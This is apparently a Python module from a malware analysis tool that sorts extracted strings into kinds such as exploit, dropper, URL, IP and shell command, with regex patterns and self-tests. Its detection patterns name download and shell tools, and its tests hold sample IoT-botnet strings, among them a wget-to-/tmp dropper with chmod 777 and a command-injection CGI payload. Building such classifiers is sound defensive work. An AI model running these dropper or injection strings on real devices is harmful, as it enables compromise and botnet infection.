"""Shape classifier for strings: what a string is (exploit, url, ip, ...).

Pure function of the value, no I/O; used by the file Overview and the cluster
Strings views."""

import re

# What a string is, most telling first. Shape beats keywords: a SOAP request that
# happens to contain "wget" is an exploit payload, not a shell command.
SHELL = r"\b(wget|curl|tftp|ftpget|busybox|chmod|sh -c|nc |netcat)\b|\$\(|`|%3B|%24%28"
HTTP_REQ = re.compile(r"^(GET|POST|PUT|HEAD|M-SEARCH|NOTIFY) \S+ HTTP/1\.[01]", re.I)
PAYLOAD = re.compile(r"<\?xml|<soap|<soapenv|cgi-bin/\S*\?|\bHTTP/1\.[01]\r?\n?", re.I)
DROPPER = re.compile(
    r"\b(wget|curl|tftp|ftpget)\b.{0,200}(://|/tmp|\||;)|chmod [+0-7ux]", re.I
)
URL = re.compile(r"^[a-z][a-z0-9+.-]*://\S+$", re.I)
IP = re.compile(r"\d{1,3}(?:\.\d{1,3}){3}(?::\d{1,5})?")
TLDS = "com|net|org|info|biz|ru|cn|su|tk|top|xyz|cc|io|me|pw|in|ir|kr|jp|de|uk|us|ws|ml|ga|cf|gq|onion"
DOMAIN = re.compile(rf"^(?:[a-z0-9-]+\.)+(?:{TLDS})(?::\d{{1,5}})?(?:/\S*)?$", re.I)
REGISTRY = re.compile(r"^(HKEY_|HK[LCU]M?\\|SOFTWARE\\)", re.I)
CMD = re.compile(
    r"^(/bin/|/usr/s?bin/|sh |busybox|cat |echo |rm |kill|cd |ps |ls |ifconfig|iptables|cmd(\.exe)?\b|powershell)",
    re.I,
)
PATH = re.compile(r"^(?:/[\w.@+-]+){2,}/?$|^[A-Za-z]:\\\S*$")
# kinds, most telling first; also the order the card ranks them in
KINDS = ("exploit", "dropper", "url", "ip", "domain", "registry", "cmd", "ua", "path")

NOISE_IP = re.compile(r"\b(127\.0\.0\.\d+|0\.0\.0\.0|255\.255\.255\.255)\b")


def string_kind(value):
    """Kind of a string, or None. Noise IPs (loopback, broadcast) are not an `ip`."""
    v = " ".join(value.split())
    if (HTTP_REQ.match(v) or PAYLOAD.search(v)) and len(v) > 60:
        return "exploit"
    if DROPPER.search(v):
        return "dropper"
    if URL.match(v):
        return "url"
    if len(v) <= 30 and IP.fullmatch(v):
        return "ip"
    if DOMAIN.match(v):
        return "domain"
    if REGISTRY.match(v):
        return "registry"
    if len(v) <= 160 and CMD.match(v):
        return "cmd"
    if v.startswith("Mozilla/"):
        return "ua"
    if len(v) <= 120 and PATH.match(v):
        return "path"
    return None


# Kinds a string can hold besides its shape: an address or a file path inside a
# command, payload or sentence. `kind=ip` finds all of them.
KIND_VERSION = 1  # bump when the rules change; the backfill redoes older docs
MIN_KIND_LEN = 6  # shorter strings are never classified
EMBED_IP = re.compile(r"(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?![\d.]*\d)(?::\d{1,5})?")
EMBED_URL = re.compile(r"\b(?:https?|ftp|tftp)://[^\s\"'<>]+", re.I)
EMBED_PATH = re.compile(
    r"(?:^|[\s\"'=;|(])(?:/(?:tmp|var|etc|bin|usr|dev|proc|sys|mnt|home|root|sbin|lib|opt)"
    r"(?:/[\w.@+-]+)+|[A-Za-z]:\\[\w.\\-]+)"
)


def _has_ip(v):
    for m in EMBED_IP.finditer(v):
        host = m.group().split(":")[0]
        if all(int(o) <= 255 for o in host.split(".")) and not NOISE_IP.search(host):
            return True
    return False


def kinds_of(value):
    """All kinds of a string, primary (`string_kind`) first. A noise IP or a
    string under MIN_KIND_LEN has none."""
    v = " ".join(value.split())
    if len(v) < MIN_KIND_LEN:
        return []
    primary = string_kind(v)
    if primary == "ip" and not _has_ip(v):
        primary = None
    out = [primary] if primary else []
    for kind, found in (
        ("ip", _has_ip),
        ("url", lambda x: bool(EMBED_URL.search(x))),
        ("path", lambda x: bool(EMBED_PATH.search(x))),
    ):
        if kind not in out and found(v):
            out.append(kind)
    return out


if __name__ == "__main__":
    k = string_kind
    assert (
        k(
            '<?xml version="1.0"?><SOAP:Envelope xmlns:SOAP="http://schemas.xmlsoap.org/soap/envelope/">'
        )
        == "exploit"
    )
    assert (
        k("/cgi-bin/urlrestart.cgi?ip=%3B$(wget -q http://%s/bot -O /tmp/.z)&url=")
        == "exploit"
    )
    assert (
        k(
            'POST /upnp/control/WANIPConn1 HTTP/1.0 Content-Type: text/xml; charset="utf-8"'
        )
        == "exploit"
    )
    assert k("wget http://1.2.3.4/bins.sh -O /tmp/x; chmod 777 /tmp/x") == "dropper"
    assert k("http://evil.example/x") == "url" and k("185.1.2.3:23") == "ip"
    assert k("update.example.ru") == "domain" and k("/var/run/x.pid") == "path"
    assert k("/bin/busybox ECCHI") == "cmd" and k("Mozilla/5.0 (X11)") == "ua"
    assert k("hello world, nothing here") is None and k("libc.so.6") is None
    ks = kinds_of
    assert ks("wget http://1.2.3.4/x -O /tmp/.z") == ["dropper", "ip", "url", "path"]
    assert ks("/bin/busybox ECCHI") == ["cmd", "path"] and ks("185.1.2.3:23") == ["ip"]
    assert ks("connecting to 1.2.3.4 failed") == ["ip"]
    assert ks("GET /x http://evil.example/a?b=1") == ["url"]
    for neg in (
        "text/html",
        "application/json",
        "300.1.1.1",
        "v1.2.3.4.5",
        "127.0.0.1",
    ):
        assert ks(neg) == [], neg
    assert ks("x=1.2.3") == [] and ks("1.2.3.4") == ["ip"]
    print("ok")
